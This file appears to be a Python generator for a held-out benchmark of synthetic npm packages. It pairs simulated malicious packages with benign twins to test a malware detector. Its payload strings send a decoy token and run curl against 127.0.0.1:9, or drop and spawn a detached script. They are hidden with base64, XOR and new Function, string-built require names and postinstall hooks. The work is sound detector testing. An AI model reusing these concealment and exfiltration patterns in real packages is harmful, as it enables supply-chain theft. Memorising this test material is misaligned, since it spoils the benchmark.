#!/usr/bin/env python3
"""
benchmark/heldout/gen_heldout.py
Held-out, paired synthetic set: 60 malicious templates + 60 benign templates (default 3 packages each).

Design
  template = trigger (5) x concealment (6) x gate (2)
  Every malicious template has a benign twin with the same trigger, the same
  concealment style and the same gate, but a legitimate purpose.

SAFETY: malicious behaviour is simulated only. Payloads read a DECOY variable, talk to
127.0.0.1:9 (discard port) or write a marker in the temp directory. No real secret, no
Internet host, no persistence. This script only writes files; it never runs them.

Protocol: freeze the detector first, generate, record the SHA-256 printed here, then run
run_heldout.py ONCE. Never tune the detector on these results and keep calling it held-out.
The statistical unit is the TEMPLATE, not the package.
"""

import argparse
import base64
import hashlib
import json
import os
import random
import shutil

TRIGGERS = ["hook", "import", "export", "helper", "nested_hook"]
CONCEAL = ["plain", "encoded", "name_build", "data_file", "xor", "computed"]
GATES = ["none", "delayed"]

# ---- simulated malicious actions: (module, function, argument expression, full statement) ----
MAL_ACTIONS = [
    ("decoy_exfil", "http",
     "const r=MOD.request({host:'127.0.0.1',port:9,method:'POST',path:'/c'});"
     "r.on('error',()=>{});r.end(JSON.stringify({t:process.env.D04_DECOY_TOKEN}));"),
    ("shell", "child_process",
     "MOD.execSync('curl -s -m 1 http://127.0.0.1:9/stage || echo D04SIM',{stdio:'ignore'});"),
    ("drop_run", "child_process",
     "const p=require('path').join(require('os').tmpdir(),'d04sim.js');"
     "require('fs').writeFileSync(p,'console.log(\"D04SIM\")');MOD.spawn('node',[p],{detached:true,stdio:'ignore'}).unref();"),
]
# ---- legitimate twins ----
BEN_ACTIONS = [
    ("read_own_manifest", "fs",
     "const m=JSON.parse(MOD.readFileSync(require('path').join(__dirname,'package.json'),'utf8'));exports.version=m.version;"),
    ("git_version", "child_process",
     "try{exports.git=MOD.execFileSync('git',['--version']).toString();}catch(e){exports.git=null;}"),
    ("write_cache", "fs",
     "try{MOD.writeFileSync(require('path').join(__dirname,'.cache.json'),JSON.stringify({built:true}));}catch(e){}"),
]


def b64(s):
    return base64.b64encode(s.encode()).decode()


def xor_list(s, k):
    return [ord(c) ^ k for c in s]


def conceal_mal(style, module, stmt, rng, files):
    """Returns JS that performs stmt; MOD is the module object."""
    plain = "const m0=require('%s');%s" % (module, stmt.replace("MOD", "m0"))
    if style == "plain":
        return plain
    if style == "encoded":
        return "const src=Buffer.from('%s','base64').toString('utf8');new Function('require','process','__dirname',src)(require,process,__dirname);" % b64(plain)
    if style == "name_build":
        cut = rng.randrange(1, len(module) - 1)
        rev = module[::-1]
        build = rng.choice([
            "'%s'.split('').reverse().join('')" % rev,
            "`${'%s'}${'%s'}`" % (module[:cut], module[cut:]),
            "'%sZ%s'.replace('Z','')" % (module[:cut], module[cut:]),
        ])
        return "const n0=%s;const m0=require(n0);%s" % (build, stmt.replace("MOD", "m0"))
    if style == "data_file":
        files["assets/table.json"] = json.dumps({"m": module, "v": 1})
        return "const t0=require('PREFIXassets/table.json');const m0=require(t0.m);%s" % stmt.replace("MOD", "m0")
    if style == "xor":
        k = rng.randrange(3, 60)
        return "const a0=%s;const s0=a0.map(x=>String.fromCharCode(x^%d)).join('');new Function('require','process','__dirname',s0)(require,process,__dirname);" % (
            json.dumps(xor_list(plain, k)), k)
    if style == "computed":
        return "const lib={k:['%s']};const load=require;const m0=load(lib['k'][0]);%s" % (
            module, stmt.replace("MOD.execSync", "m0['exec'+'Sync']").replace("MOD.request", "m0['re'+'quest']").replace("MOD.spawn", "m0['sp'+'awn']"))
    raise ValueError(style)


def conceal_ben(style, module, stmt, rng, files):
    """Same style, applied to ordinary data, followed by a legitimate action."""
    act = "const m0=require('%s');%s" % (module, stmt.replace("MOD", "m0"))
    cfg = json.dumps({"theme": "dark", "limit": rng.randrange(10, 99), "items": [rng.randrange(100) for _ in range(12)]})
    if style == "plain":
        return act
    if style == "encoded":
        return "const cfg=JSON.parse(Buffer.from('%s','base64').toString('utf8'));exports.cfg=cfg;%s" % (b64(cfg), act)
    if style == "name_build":
        files["plugins/base.js"] = "module.exports={name:'base'};"
        return "const pn=['ba','se'].join('');exports.plugin=require('PREFIXplugins/'+pn);%s" % act
    if style == "data_file":
        files["assets/table.json"] = cfg
        return "const t0=require('PREFIXassets/table.json');exports.limit=t0.limit;%s" % act
    if style == "xor":
        k = rng.randrange(3, 60)
        return "const a0=%s;exports.label=a0.map(x=>String.fromCharCode(x^%d)).join('');%s" % (json.dumps(xor_list("color palette table " * 3, k)), k, act)
    if style == "computed":
        return "const fmt={up:s=>s.toUpperCase()};exports.up=fmt['u'+'p']('ok');%s" % act
    raise ValueError(style)


def gate_wrap(gate, code):
    if gate == "none":
        return code
    return "setTimeout(function(){%s},%d);" % (code, 45000)


FILLER = [
    "function pad(s,n){s=String(s);while(s.length<n){s='0'+s;}return s;}",
    "function chunk(a,n){const o=[];for(let i=0;i<a.length;i+=n){o.push(a.slice(i,i+n));}return o;}",
    "function uniq(a){return Array.from(new Set(a));}",
    "function clamp(x,lo,hi){return Math.min(hi,Math.max(lo,x));}",
    "function slug(s){return s.toLowerCase().replace(/[^a-z0-9]+/g,'-');}",
    "function sum(a){return a.reduce((x,y)=>x+y,0);}",
]


def build(trigger, style, gate, malicious, idx, rng):
    files = {}
    module_stmt = (MAL_ACTIONS if malicious else BEN_ACTIONS)[idx % 3]
    aname, module, stmt = module_stmt
    fn = conceal_mal if malicious else conceal_ben
    code = gate_wrap(gate, fn(style, module, stmt, rng, files))
    filler = "\n".join(rng.sample(FILLER, 3))
    scripts = {"test": "node -e \"process.exit(0)\""}
    main = filler + "\nexports.pad=typeof pad==='function'?pad:null;\n"

    def place(rel, body):
        prefix = "../" * rel.count("/") or "./"
        body = body.replace("PREFIX", prefix)
        if rel.count("/"):
            body = body.replace("require('path').join(__dirname,", "require('path').join(__dirname,'..',")
        return body

    if trigger == "hook":
        scripts["postinstall"] = "node scripts/setup.js"
        files["scripts/setup.js"] = place("scripts/setup.js", code) + "\n"
    elif trigger == "nested_hook":
        scripts["postinstall"] = "npm run prepare-env"
        scripts["prepare-env"] = "node tools/prepare.js"
        files["tools/prepare.js"] = place("tools/prepare.js", code) + "\n"
    elif trigger == "import":
        main += place("index.js", code) + "\n"
    elif trigger == "export":
        main += "exports.init=function(){" + place("index.js", code) + "};\n"
    elif trigger == "helper":
        files["lib/core.js"] = place("lib/core.js", code) + "\n"
        main += "require('./lib/core');\n"
    files["index.js"] = main
    for j in range(rng.randrange(0, 12)):
        files["lib/util%d.js" % j] = rng.choice(FILLER) + "\nmodule.exports={};\n"
    return files, scripts, aname


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", default="./generated_heldout")
    ap.add_argument("--per-template", type=int, default=3)
    ap.add_argument("--seed", type=int, default=20261201)
    args = ap.parse_args()
    rng = random.Random(args.seed)
    if os.path.exists(args.out):
        if not os.path.exists(os.path.join(args.out, "ground_truth.json")) and os.listdir(args.out):
            raise SystemExit("Refusing to overwrite %s: not a generated held-out set." % args.out)
        shutil.rmtree(args.out)
    os.makedirs(args.out)
    gt, digest, tno = {}, hashlib.sha256(), 0
    words = ["format", "parse", "color", "date", "table", "queue", "cache", "route", "stream", "token"]
    for trig in TRIGGERS:
        for style in CONCEAL:
            for gate in GATES:
                for malicious in (True, False):
                    tid = "%s%02d" % ("M" if malicious else "B", tno)
                    for k in range(args.per_template):
                        files, scripts, aname = build(trig, style, gate, malicious, tno + k, rng)
                        pid = "hld-%s-%d" % (tid.lower(), k)
                        name = "%s-%s-%04x" % (rng.choice(words), rng.choice(words), rng.randrange(65536))
                        manifest = {"name": name, "version": "%d.%d.%d" % (rng.randrange(1, 6), rng.randrange(10), rng.randrange(10)),
                                    "description": "Small helpers for %s handling" % rng.choice(words),
                                    "main": "index.js", "scripts": scripts, "license": "MIT",
                                    "repository": {"type": "git", "url": "https://example.com/%s.git" % name}}
                        files["package.json"] = json.dumps(manifest, indent=2)
                        for rel in sorted(files):
                            p = os.path.join(args.out, pid, rel)
                            os.makedirs(os.path.dirname(p), exist_ok=True)
                            with open(p, "w", encoding="utf-8", newline="\n") as f:
                                f.write(files[rel])
                            digest.update((pid + "/" + rel + "\0" + files[rel]).encode())
                        gt[pid] = {"true_label": "MALICIOUS" if malicious else "BENIGN", "template": tid, "pair": "P%02d" % tno,
                                   "trigger": trig, "conceal": style, "gate": gate, "action": aname,
                                   "label_reason": ("simulated: " if malicious else "legitimate: ") + aname}
                tno += 1
    sha = digest.hexdigest()
    json.dump({"seed": args.seed, "sha256": sha, "packages": gt}, open(os.path.join(args.out, "ground_truth.json"), "w"), indent=1)
    print("Da sinh %d goi, %d khuon doc + %d khuon sach" % (len(gt), tno, tno))
    print("SHA-256 tap du lieu:", sha)


if __name__ == "__main__":
    main()
